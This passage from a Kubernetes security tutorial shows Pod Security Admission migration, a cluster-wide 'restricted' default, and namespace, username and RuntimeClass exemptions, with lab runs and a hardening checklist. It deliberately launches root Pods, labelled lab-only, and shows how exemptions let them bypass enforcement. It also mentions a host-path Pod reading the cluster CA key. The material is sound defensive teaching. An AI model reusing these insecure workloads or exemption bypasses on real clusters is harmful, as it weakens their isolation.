adds a rule to `restricted` changes what the label means for a namespace that
nobody touched. The pin makes that a decision. The
[version paragraph](#pod-security-levels-modes-and-exceptions) below says to
pin on a regulated cluster, and this run is the measured difference.

**After enforce: a workload that missed the migration (12h).** A Deployment
that nobody migrated is not refused at `kubectl create`. Enforce is not applied
to workload objects, only to the Pods they create, so the Deployment exists and
its ReplicaSet fails. The command below is a deliberate root workload, for the
lab cluster only. The script waits a few seconds for the ReplicaSet to report
before it reads the condition.

```sh
kubectl create deployment late-comer --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 -n p05-02-legacy -- sleep 3600
kubectl get deployment late-comer -n p05-02-legacy
kubectl get rs -n p05-02-legacy -l app=late-comer -o jsonpath='{.items[0].status.conditions[?(@.type=="ReplicaFailure")].message}'
```

<!-- gate: output -->

```
Warning: would violate PodSecurity "restricted:latest": allowPrivilegeEscalation != false (container "busybox" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "busybox" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "busybox" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "busybox" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
deployment.apps/late-comer created
# ...
NAME         READY   UP-TO-DATE   AVAILABLE   AGE
late-comer   0/1     0            0           0s
# ...
pods "late-comer-799976f7fb-lt7mg" is forbidden: violates PodSecurity "restricted:v1.37": allowPrivilegeEscalation != false (container "busybox" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "busybox" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "busybox" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "busybox" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
```

The warning at create time comes from the warn label, which follows `latest`.
The Deployment shows `0/1` with no Pod, and the ReplicaSet's `ReplicaFailure`
condition holds the refusal. It names `restricted:v1.37`, which is the pinned
enforce label. A migration that goes wrong is undone by putting `enforce` back
at the old level, which is `baseline` here. Step 12i deletes both namespaces,
and it is not quoted: the [Clean up](#clean-up) step above shows the pattern.

### A cluster-wide default and an exemption

The labels above belong to one namespace. A namespace with no labels is judged
by the cluster's default, and
[00.07](../00-foundations/07-local-cluster-setup.md#why-restricted-is-the-cluster-default)
builds a kind cluster whose default is `restricted`, with the file that sets
it. This subsection takes the other half of that file, which 00.07 keeps
short: a pinned version, and the `exemptions` list.

`exemptions` holds three arrays: `usernames`, `runtimeClasses` and
`namespaces`. A request that matches an entry is ignored, and "all enforce,
audit and warn behaviors are skipped"
([PSA exemptions](https://kubernetes.io/docs/concepts/security/pod-security-admission/#exemptions)).
An entry in the list is how a Pod gets past the standard without a label that
says so, which is why the list is worth reading.

The lab needs its own cluster. The API server takes the file through the
`--admission-control-config-file` flag, so a new file means a new API server
process. The harness gave part one a kind cluster built from 00.07's
config, and the script then created a second cluster, `p05-02-psa`, beside it
and deleted it at the end (step 12p, not quoted).

**The files (12j).** Both are printed with `cat`, so the output is the exact
content. The AdmissionConfiguration differs from 00.07's in two ways. The
default version is `v1.37`, for the same reason as the pin in the migration.
And the two lists that 00.07 leaves empty, `usernames` and `runtimeClasses`,
hold one entry each, while `namespaces` adds `p05-02-exempt` to the four that
kind needs. The kind config mounts the file into the control-plane node and
points the API server at it through a kubeadm `v1beta4` patch. In `v1beta4`,
`extraArgs` is a list of `name` and `value` pairs. The Kubernetes tutorial on
[cluster-level Pod Security](https://kubernetes.io/docs/tutorials/security/cluster-level-pss/)
shows the older map form, which is the `v1beta3` shape
([kubeadm v1beta4](https://kubernetes.io/docs/reference/config-api/kubeadm-config.v1beta4/)).
The `extraVolumes` entry makes the mounted directory visible inside the API
server's Pod.

```sh
cat psa/pod-security-admission.yaml
cat psa/kind.yaml
```

<!-- gate: output -->

```
apiVersion: apiserver.config.k8s.io/v1
kind: AdmissionConfiguration
plugins:
  - name: PodSecurity
    configuration:
      apiVersion: pod-security.admission.config.k8s.io/v1
      kind: PodSecurityConfiguration
      defaults:
        enforce: restricted
        enforce-version: v1.37
        audit: restricted
        audit-version: v1.37
        warn: restricted
        warn-version: v1.37
      exemptions:
        usernames:
          - p05-02-breakglass
        runtimeClasses:
          - p05-02-exempt-rc
        namespaces:
          - kube-system
          - kube-public
          - kube-node-lease
          - local-path-storage
          - p05-02-exempt
# ...
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
nodes:
  - role: control-plane
    image: kindest/node:v1.37.0@sha256:a1ed56cfb0e7b93589bdf97c8cd566405a265939e3620fc4f5de89adff580ae5
    extraMounts:
      - hostPath: psa/pod-security-admission.yaml
        containerPath: /etc/kubernetes/policies/pod-security-admission.yaml
        readOnly: true
    kubeadmConfigPatches:
      - |
        apiVersion: kubeadm.k8s.io/v1beta4
        kind: ClusterConfiguration
        apiServer:
          extraArgs:
            - name: admission-control-config-file
              value: /etc/kubernetes/policies/pod-security-admission.yaml
          extraVolumes:
            - name: pod-security-config
              hostPath: /etc/kubernetes/policies
              mountPath: /etc/kubernetes/policies
              readOnly: true
              pathType: DirectoryOrCreate
```

**The cluster, and the flag read back (12k).** Run `kind create cluster` from
the directory that holds `psa/`, because the `hostPath` is relative. The
`bin/kind` below is the kind v0.33.0 binary that step 12a downloaded and
checked against the SHA-256 that the release publishes; any kind v0.33.0 you
already trust does the same. `--quiet` makes the create command print nothing.
It also switches kubectl's current context to the new cluster, so every
command from here runs against `p05-02-psa`. The script checks that before it
goes on, and stops with exit 2 if the context is anything else. The last
command reads the flag back from the API server's own command line, so the
check does not rest on the config file.

```sh
bin/kind create cluster --name p05-02-psa --config psa/kind.yaml --wait 180s --quiet
kubectl config current-context
kubectl get nodes
kubectl -n kube-system wait --for=condition=Ready pod -l component=kube-apiserver --timeout=120s
kubectl -n kube-system get pod -l component=kube-apiserver -o jsonpath='{.items[0].spec.containers[0].command}' | tr ',' '\n' | grep admission-control-config-file
```

<!-- gate: output -->

```
kind-p05-02-psa
# ...
NAME                       STATUS   ROLES           AGE   VERSION
p05-02-psa-control-plane   Ready    control-plane   21s   v1.37.0
# ...
pod/kube-apiserver-p05-02-psa-control-plane condition met
# ...
"--admission-control-config-file=/etc/kubernetes/policies/pod-security-admission.yaml"]
```

**The default, and an exempt namespace (12l).** Two namespaces:
`p05-02-plain` has no Pod Security labels, so the cluster default applies to
it, and `p05-02-exempt` is on the exemption list and also carries
`enforce=restricted` and `enforce-version=v1.37`. The two `kubectl run`
commands make the same root Pod, with no `securityContext`. They are
deliberate and insecure, for the lab cluster only.

```sh
kubectl create namespace p05-02-plain
kubectl create namespace p05-02-exempt
kubectl label namespace p05-02-exempt pod-security.kubernetes.io/enforce=restricted pod-security.kubernetes.io/enforce-version=v1.37
kubectl get ns p05-02-plain p05-02-exempt --show-labels
kubectl run root-default --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 --restart=Never -n p05-02-plain -- sleep 3600
kubectl run root-exempt --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 --restart=Never -n p05-02-exempt -- sleep 3600
kubectl wait --for=condition=Ready pod/root-exempt -n p05-02-exempt --timeout=120s
kubectl exec -n p05-02-exempt root-exempt -- id
```

<!-- gate: output -->

```
namespace/p05-02-plain created
# ...
namespace/p05-02-exempt created
# ...
namespace/p05-02-exempt labeled
# ...
NAME            STATUS   AGE   LABELS
p05-02-plain    Active   0s    kubernetes.io/metadata.name=p05-02-plain
p05-02-exempt   Active   0s    kubernetes.io/metadata.name=p05-02-exempt,pod-security.kubernetes.io/enforce-version=v1.37,pod-security.kubernetes.io/enforce=restricted
# ...
Error from server (Forbidden): pods "root-default" is forbidden: violates PodSecurity "restricted:v1.37": allowPrivilegeEscalation != false (container "root-default" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "root-default" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "root-default" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "root-default" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
# ...
pod/root-exempt created
# ...
pod/root-exempt condition met
# ...
uid=0(root) gid=0(root) groups=0(root),10(wheel)
```

The unlabelled namespace refuses the root Pod, and the refusal names
`restricted:v1.37`, so the default applied at its pinned version. The exempt
namespace admits the same Pod, which runs as `uid=0(root)`, though the
namespace carries `enforce=restricted`. The exemption wins over the label.
The upstream page says an exempt request skips every enforce, audit and warn
behaviour. It does not say what happens to a namespace's own labels, and the
run answers that: they do not bring the check back. A reviewer who reads the
label sees `restricted` and is wrong. An exempt namespace needs a registry
entry like any other exception, as the rules under
[Exceptions, not exemptions](#pod-security-levels-modes-and-exceptions) say.

**The username exemption (12m).** A username exemption applies to requests
from that authenticated or impersonated user. The lab impersonates two users
with `--as`. The caller needs the right to impersonate
([user impersonation](https://kubernetes.io/docs/reference/access-authn-authz/user-impersonation/)),
which the kind admin kubeconfig already has. `--as-group=system:masters` gives
the impersonated user enough RBAC to create Pods and Deployments, so that only
Pod Security can refuse the request. The exemption keys on the username
alone. Only `p05-02-breakglass` is listed. The third command creates a
Deployment as the exempt user.

```sh
kubectl run root-breakglass --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 --restart=Never -n p05-02-plain --as=p05-02-breakglass --as-group=system:masters -- sleep 3600
kubectl run root-other --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 --restart=Never -n p05-02-plain --as=p05-02-other --as-group=system:masters -- sleep 3600
kubectl create deployment root-deploy --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 -n p05-02-plain --as=p05-02-breakglass --as-group=system:masters -- sleep 3600
kubectl get deployment root-deploy -n p05-02-plain
kubectl get rs -n p05-02-plain -l app=root-deploy -o jsonpath='{.items[0].status.conditions[?(@.type=="ReplicaFailure")].message}'
```

<!-- gate: output -->

```
pod/root-breakglass created
# ...
Error from server (Forbidden): pods "root-other" is forbidden: violates PodSecurity "restricted:v1.37": allowPrivilegeEscalation != false (container "root-other" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "root-other" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "root-other" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "root-other" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
# ...
deployment.apps/root-deploy created
# ...
NAME          READY   UP-TO-DATE   AVAILABLE   AGE
root-deploy   0/1     0            0           0s
# ...
pods "root-deploy-7b795465c7-7zlz6" is forbidden: violates PodSecurity "restricted:v1.37": allowPrivilegeEscalation != false (container "busybox" must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container "busybox" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or container "busybox" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container "busybox" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")
```

The exempt user creates a root Pod directly, and the other user is refused.
The exempt user's Deployment is created, and its Pod is not: the Deployment
shows `0/1`, and the ReplicaSet's condition holds the refusal. The ReplicaSet
controller creates the Pod under its own identity, and that identity is not
exempt. The upstream caution is that exempting an end user covers only the
Pods they create directly, and that controller service accounts such as
`system:serviceaccount:kube-system:replicaset-controller` "should generally
not be exempted" (same page). So a username exemption is narrower than it
looks, and it is no fix for a workload that cannot meet `restricted`.

**The RuntimeClass exemption (12n).** A RuntimeClass has two significant
fields, `metadata.name` and `handler`
([RuntimeClass](https://kubernetes.io/docs/concepts/containers/runtime-class/)).
This one names the `runc` handler, which the kind node already has, and its
name is on the exemption list.

```yaml
apiVersion: node.k8s.io/v1
kind: RuntimeClass
metadata:
  name: p05-02-exempt-rc
handler: runc
```

Save it as `runtimeclass.yaml`.

```sh
kubectl apply -f runtimeclass.yaml
kubectl run root-rc --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 --restart=Never -n p05-02-plain --overrides='{"spec":{"runtimeClassName":"p05-02-exempt-rc"}}' -- sleep 3600
kubectl wait --for=condition=Ready pod/root-rc -n p05-02-plain --timeout=120s
kubectl get pod root-rc -n p05-02-plain -o jsonpath='{.spec.runtimeClassName}{"\n"}'
```

<!-- gate: output -->

```
runtimeclass.node.k8s.io/p05-02-exempt-rc created
# ...
pod/root-rc created
# ...
pod/root-rc condition met
# ...
p05-02-exempt-rc
```

A root Pod that names the exempt class is admitted in a namespace with no
labels, and it becomes Ready. Anyone who can create a Pod and name the class
gets past the standard, so this is a poor exemption for anything but a
sandboxed runtime that gives the isolation `restricted` would. The RuntimeClass
page recommends that its write operations be restricted to the cluster
administrator. With an exempt class, that stops being a tidiness rule:
whoever can create or change a RuntimeClass can open the exemption.

**The counter (12o).** The API server counts exempt requests in
`pod_security_exemptions_total`, "the number of exempt requests, not counting
ignored or out of scope requests"
([PSA metrics](https://kubernetes.io/docs/concepts/security/pod-security-admission/#metrics)).
Read it before and after one more exempt Pod. The value does not start at
zero, so read the rise and not the number.

```sh
kubectl get --raw /metrics | grep -F 'pod_security_exemptions_total{request_operation="create",resource="pod"'
kubectl run root-metric --image=busybox@sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662 --restart=Never -n p05-02-exempt -- sleep 3600
kubectl get --raw /metrics | grep -F 'pod_security_exemptions_total{request_operation="create",resource="pod"'
```

<!-- gate: output -->

```
pod_security_exemptions_total{request_operation="create",resource="pod",subresource=""} 18
# ...
pod/root-metric created
# ...
pod_security_exemptions_total{request_operation="create",resource="pod",subresource=""} 19
```

The counter rose from 18 to 19. This is how to see that an exemption is in
use, because the namespace labels never show it.

**Rules from this lab.**

- The default stays `restricted`. An exemption is a line in a file the API
  server reads, not a label, so review it like a registry entry: a reason, an
  owner and an expiry.
- Prefer the namespace exemption, recorded in the registry, over a username or
  a RuntimeClass. A namespace is a place the platform team can name and
  review. A username or a class travels with whoever holds it.
- The registry gate reads namespace labels, and it cannot see this file. A
  person keeps the two in step, so check `exemptions` whenever a namespace
  admits a Pod its label says it should not (see
  [the Quick Reference](#quick-reference)).
- Never exempt a controller service account to make a workload start. Fix
  the Pod template.

**Cited, not run.** Three things in these two subsections come from the
upstream pages and were not run:

- The audit annotation that `audit` mode writes to the audit log
  ([PSA](https://kubernetes.io/docs/concepts/security/pod-security-admission/)).
  The cluster records no audit log.
- An exempt controller service account. The upstream caution warns against
  it, so the lab does not try it.
- A RuntimeClass whose handler is a sandboxed runtime, which is what such an
  exemption is meant for. The lab's handler is `runc`.

Teardown (steps 12i and 12p) deletes the namespaces, the RuntimeClass and the
second cluster. It is not quoted.

## Pod Security: levels, modes, and exceptions

PSA selects a standard per namespace through labels, and nothing else. The
standards are the table in the mental model. Three details decide how to use
them.

**Modes.** `enforce` rejects a violating Pod at admission. For workload objects
such as Deployments, enforce is not applied to the object, only to the Pods it
creates. `audit` and `warn` are applied to the workload objects as well, so a
Deployment with a bad template produces a `Warning:` line in a dry run, which is
the signal the Bookstore check reads
([PSA docs](https://kubernetes.io/docs/concepts/security/pod-security-admission/)).
Set all three at the same level, so a regression that gets past review still
shows up. Roll out in the order `warn`, `audit`, `enforce`, and never the other
way round. A dry run of `enforce` comes first, because it names the Pods that
would break, and
[Migrating a namespace to restricted](#migrating-a-namespace-to-restricted)
runs the whole order.

**Version.** The `-version` label pins the ruleset to a Kubernetes minor, such
as `v1.37`, or follows the newest with `latest`. `latest` is right while you
test upgrades. A regulated cluster pins the version, so an upgrade cannot change
what `restricted` means without a deliberate change.
[Why the pin matters](#migrating-a-namespace-to-restricted) shows the same Pod
admitted at `restricted:v1.18` and refused at `restricted:v1.37`.

**Exceptions, not exemptions.** Some legitimate workloads cannot run under
`restricted`, and they are not a reason to loosen the default.

- Falco's modern eBPF driver needs at least `CAP_SYS_PTRACE`,
  `CAP_SYS_RESOURCE`, `CAP_BPF` and `CAP_PERFMON`, and the container example
  on the same page mounts host paths such as `/proc` and `/etc` ([Falco
  container setup](https://falco.org/docs/setup/container/)). The `restricted`
  standard lets a Pod add back only `NET_BIND_SERVICE`. The `baseline`
  standard allows added capabilities only from a short list that holds none of
  those four, and it forbids `hostPath` volumes ([Pod Security
  Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/)).
  The levels are not stated for Falco anywhere upstream. This is read from the
  two pages: Falco's lowest working level is `privileged`.
- node-exporter's example runs with `--net="host"` and `--pid="host"`, and
  mounts the node's `/` read-only at `/host` with `--path.rootfs=/host` ([its
  README](https://github.com/prometheus/node_exporter#docker)). The `baseline`
  standard forbids host namespaces and `hostPath`, so node-exporter's lowest
  working level is also `privileged`.

The labels cannot be tuned to fit. They select a level and a version and nothing
between them, so there is no "baseline plus host networking". The other route is
an exemption in the admission controller configuration, which a namespace label
does not show. The
[PSA exemptions](https://kubernetes.io/docs/concepts/security/pod-security-admission/#exemptions)
page describes it, and
[A cluster-wide default and an exemption](#a-cluster-wide-default-and-an-exemption)
builds one and shows an exempt namespace admitting a root Pod although it
carries an `enforce` label.

The rules the guide applies:

- The default stays `restricted`. A workload that needs more lives in its
  **own namespace**, labelled with the lowest level it works under, and only
  that namespace.
- If the privilege is for an optional feature, turn the feature off instead.
- Record each exception in the one registry with its reason, the chapter that
  owns it, and an expiry within twelve months, so it is revisited rather than
  forgotten. The registry is taught in
  [05.09](09-running-security-on-a-platform-team.md).
- A Pod in a privileged namespace can do what the node allows, so RBAC must
  limit who may create Pods there. [ch.01](01-authn-authz-rbac.md) sets that
  limit.

Never weaken an application namespace to fit an agent. Move the agent.

## How it works under the hood

[01.01](../01-core-workloads/01-pods.md#baseline) explains what each baseline
field does to the running container. The parts specific to Pod security:

- **Capabilities, `no_new_privs` and seccomp** are explained field by field in
  [01.01](../01-core-workloads/01-pods.md#baseline). The read-outs above show
  what each one did in this lab: `CapEff` is the full mask on the privileged
  Pod and zero on the hardened one, and the hardened victim reads
  `NoNewPrivs: 1` and `Seccomp: 2`.
- **AppArmor and SELinux** confine a process with a Linux Security Module, set
  through `securityContext.appArmorProfile` and `securityContext.seLinuxOptions`.
  Both are covered in [05.05](05-kernel-isolation.md).
- **PSA is a fixed policy that a namespace label selects.** It evaluates the
  Pod's `securityContext` and volume types against the standard, and it writes
  no rules of its own. Beyond the three standards, a policy engine or a
  ValidatingAdmissionPolicy does the job, and
  [05.07](07-admission-control-and-policy-as-code.md) covers that
.
- **PodSecurityPolicy is gone.** It was removed in Kubernetes v1.25, and its
  replacement is the namespace label above. A runbook that tells you to write a
  `PodSecurityPolicy` describes a removed API.

## Production notes

> **In production:** label every application namespace `enforce: restricted`,
> with `audit` and `warn` at the same level, and roll the label out as `warn`,
> then `audit`, then `enforce`. A namespace at `privileged` is an open door, and
> `baseline` is a minimum, not a goal.

> **In production:** pin the `-version` label on regulated clusters, so a
> Kubernetes upgrade cannot change what `restricted` means without a decision.

> **In production:** prefer purpose-built non-root images, so `restricted` costs
> nothing. For stock images that assume root, do what the Bookstore does: a
> specific non-root UID, an `fsGroup` for the data volume, a read-only root with
> an `emptyDir` for each path the image writes, and a test that the image boots.
> An image that cannot run on a read-only root is an exception: record it, with
> its reason, its chapter and an expiry.

> **In production (managed clusters):** PSA is part of the API server, so the
> labels are the same on any cluster that runs them. Operating a managed cluster
> is taught in [Part 10](../10-cloud-and-managed-kubernetes/01-managed-kubernetes-model.md),
> and runtime defense on a cloud cluster in
> [14.13](../14-eks-in-production-a-to-z/13-runtime-defense-and-container-security.md).

## Quick Reference

```sh
kubectl label ns <NS> \
  pod-security.kubernetes.io/enforce=restricted \
  pod-security.kubernetes.io/enforce-version=latest \
  pod-security.kubernetes.io/audit=restricted \
  pod-security.kubernetes.io/audit-version=latest \
  pod-security.kubernetes.io/warn=restricted \
  pod-security.kubernetes.io/warn-version=latest --overwrite
kubectl apply --dry-run=server -f pod.yaml
kubectl get ns <NS> --show-labels | tr ',' '\n' | grep pod-security
kubectl explain pod.spec.securityContext --recursive
kubectl explain pod.spec.containers.securityContext --recursive
```

Migrating a namespace to `restricted`, in order (steps 12c to 12f). Dry run,
then warn and audit, then check the fixed manifests, then enforce pinned:

```sh
kubectl label --dry-run=server --overwrite ns <NS> pod-security.kubernetes.io/enforce=restricted
kubectl label --overwrite ns <NS> pod-security.kubernetes.io/warn=restricted pod-security.kubernetes.io/warn-version=latest pod-security.kubernetes.io/audit=restricted pod-security.kubernetes.io/audit-version=latest
kubectl apply --dry-run=server -f fixed.yaml
kubectl label --overwrite ns <NS> pod-security.kubernetes.io/enforce=restricted pod-security.kubernetes.io/enforce-version=v1.NN
# Rollback: enforce the level the namespace had before. For p05-02-legacy,
# the namespace of step 12b, that is baseline.
kubectl label --overwrite ns p05-02-legacy pod-security.kubernetes.io/enforce=baseline
```

The `exemptions` keys of a PodSecurity AdmissionConfiguration. The API
server reads the file through `--admission-control-config-file`, and it is
read when the API server starts:

```yaml
exemptions:
  usernames: []        # direct Pod creates only, never a controller account
  runtimeClasses: []   # any Pod author who can name the class gets through
  namespaces: []       # the labels on these namespaces are ignored
```

The minimal `restricted`-compliant skeleton, which is the baseline in short. The
image is pinned by digest unless you built it:

```yaml
spec:
  serviceAccountName: app-sa             # never `default`
  automountServiceAccountToken: false
  securityContext:                       # pod-level
    runAsNonRoot: true
    runAsUser: 65532
    runAsGroup: 65532
    seccompProfile: { type: RuntimeDefault }
  containers:
    - name: app
      securityContext:                   # container-level
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true     # + an emptyDir for any writable path
        capabilities: { drop: ["ALL"] }  # add back only NET_BIND_SERVICE if <1024
      resources:
        requests: { cpu: 10m, memory: 16Mi }
        limits: { memory: 32Mi }
      volumeMounts: [ { name: tmp, mountPath: /tmp } ]
  volumes: [ { name: tmp, emptyDir: {} } ]
# namespace: pod-security.kubernetes.io/enforce: restricted (+ -version)
```

Checklist:

- [ ] `runAsNonRoot: true`, with a non-zero `runAsUser`; the image is not built
  to run as root
- [ ] `capabilities.drop: ["ALL"]`, with only proven additions
- [ ] `allowPrivilegeEscalation: false`, and never `privileged: true`
- [ ] `seccompProfile.type: RuntimeDefault`, or a vetted `Localhost` profile
- [ ] `readOnlyRootFilesystem: true`, with an `emptyDir` for each writable path,
  remembering that an `emptyDir` is executable too
- [ ] Only `restricted`-allowed volume types, and no `hostPath`, host ports or
  host namespaces
- [ ] Namespace labelled `enforce: restricted` (+ `audit`, `warn` and
  `-version`)
- [ ] During a migration, `enforce-version` pinned to a minor, with `warn` and
  `audit` left at `latest`
- [ ] Every exemption (namespace, username or runtime class) has a registry
  entry, and none is a controller service account
- [ ] Server dry run of every workload shows no `Warning:` line, in a namespace
  that carries the labels

## Test your understanding

> Try each before opening the answer drawer. The act of trying is the exercise;
> the answer is the check.

1. **Your teammate says: "We have RBAC, so why do we also need Pod Security
   Admission?" Name the layer each one defends in one sentence.**
    <details><summary>Show answer</summary>

    RBAC controls which API calls a principal can make. PSA controls which
    kernel-level privileges a Pod may be admitted with. A Pod that RBAC allows
    can still mount the node's root and read the cluster CA key, as
    `escape-hostpath` did, so the two defend different layers.

    </details>

2. **In the lab, the root Pod with every capability dropped read the CA key, and
   the UID 65532 Pod did not. Both held an empty capability set. Why?**
    <details><summary>Show answer</summary>

    The key is owned by root with mode `600`. The root Pod is UID 0, which is the
    owner, so the owner bits allow the read, and no capability is needed. The
    UID 65532 Pod is neither the owner nor in the owning group, and it has no
    capability that would override the permission check. Only the UID changed,
    which is why `runAsNonRoot` and a non-zero `runAsUser` belong in the
    baseline.

    </details>

3. **The team wants a node-exporter DaemonSet in a namespace that enforces
   `restricted`. What do you tell them, and what is the right fix?**
    <details><summary>Show answer</summary>

    node-exporter's example needs host networking, host PID and a read-only
    mount of the node's root, and `restricted` and `baseline` both refuse all
    three. Do not weaken the application namespace. Put node-exporter in its
    own namespace labelled `privileged`, which is the lowest standard it works
    under, and record the exception with its reason, owning chapter and an
    expiry within twelve months. See "Exceptions, not exemptions" above.
    [06.01](../06-production-readiness/01-observability-metrics.md) does this
    for kube-prometheus-stack, with the chart's
    `prometheus-node-exporter.namespaceOverride`.

    </details>

4. **The baseline namespace admitted a default Pod with a warning, but refused
   the `hostPID` Pod. Which field refused it, and why was the default Pod
   still admitted?**

    <details><summary>Show answer</summary>

    The `hostPID` Pod was refused for host namespaces, which `baseline` forbids.
    The default Pod has no `securityContext` and no host field, so `baseline`
    admits it. Its missing non-root, drop-all and escalation fields are a
    `restricted` requirement, and `warn` reported them without refusing the Pod.

    </details>

5. **A namespace passed a clean dry run of `enforce=restricted`. A CronJob in
   it is refused when it next fires. How can that happen?**
    <details><summary>Show answer</summary>

    The dry run judges the Pods that exist, and a CronJob has none between
    runs. The migration page names CronJobs among the workloads such a dry run
    can miss. When the CronJob fires, the Job asks for a Pod, and enforce
    judges that Pod at admission. Warn and audit judge the CronJob's Pod
    template when it is written, so they show the problem before the first
    run. Step 12d shows the warning on the CronJob. The lab did not fire
    the CronJob.

    </details>

6. **A namespace carries `enforce: restricted`, yet a root Pod is admitted in
   it. Name two places to look.**
    <details><summary>Show answer</summary>

    Look at the exemptions in the API server's AdmissionConfiguration: a
    namespace on the `namespaces` list is exempt whatever its labels say, and a
    Pod is also exempt when the user's name is on `usernames` or its
    `runtimeClassName` is on `runtimeClasses`. Step 12k reads the
    `--admission-control-config-file` flag back from the API server, and step
    12o reads `pod_security_exemptions_total`, which rises when an exemption is
    used.

    </details>

7. **You exempt a platform engineer's username. They create a Deployment whose
   Pod template runs as root. What happens, and why?**
    <details><summary>Show answer</summary>

    The Deployment is created, and its Pods are refused. The ReplicaSet
    controller creates the Pods under its own identity, which is not exempt, so
    the ReplicaSet reports the refusal and the Deployment stays at `0/1`
    (step 12m). The username exemption covers only the Pods that user creates
    directly. Do not exempt the controller's service account to fix it. Make
    the Pod template meet `restricted`.

    </details>

## Further reading

- **Ibryam & Huß, _Kubernetes Patterns_ 2e, ch.23 _Process Containment_**:
  dropping privileges, capabilities, and the threat model behind running
  containers unprivileged.
- **Rosso et al., _Production Kubernetes_, ch.8 "Admission Control"**: enforcing
  Pod security at admission, and the migration from PSP to PSA.
- Official:
  <https://kubernetes.io/docs/concepts/security/pod-security-standards/>,
  <https://kubernetes.io/docs/concepts/security/pod-security-admission/>,
  <https://kubernetes.io/docs/tasks/configure-pod-container/security-context/>,
  and user namespaces,
  <https://kubernetes.io/docs/concepts/workloads/pods/user-namespaces/>.
- kind's "a node is a container": <https://kind.sigs.k8s.io/docs/design/initial/>.
- The migration playbook's sources: migrating a namespace with a dry run, audit
  and warn,
  <https://kubernetes.io/docs/tasks/configure-pod-container/migrate-from-psp/>.
- The AdmissionConfiguration file and its flag:
  <https://kubernetes.io/docs/tasks/configure-pod-container/enforce-standards-admission-controller/>.
  The kind walk-through for a cluster-wide default:
  <https://kubernetes.io/docs/tutorials/security/cluster-level-pss/>.
- The exemption counter, `pod_security_exemptions_total`:
  <https://kubernetes.io/docs/concepts/security/pod-security-admission/#metrics>.
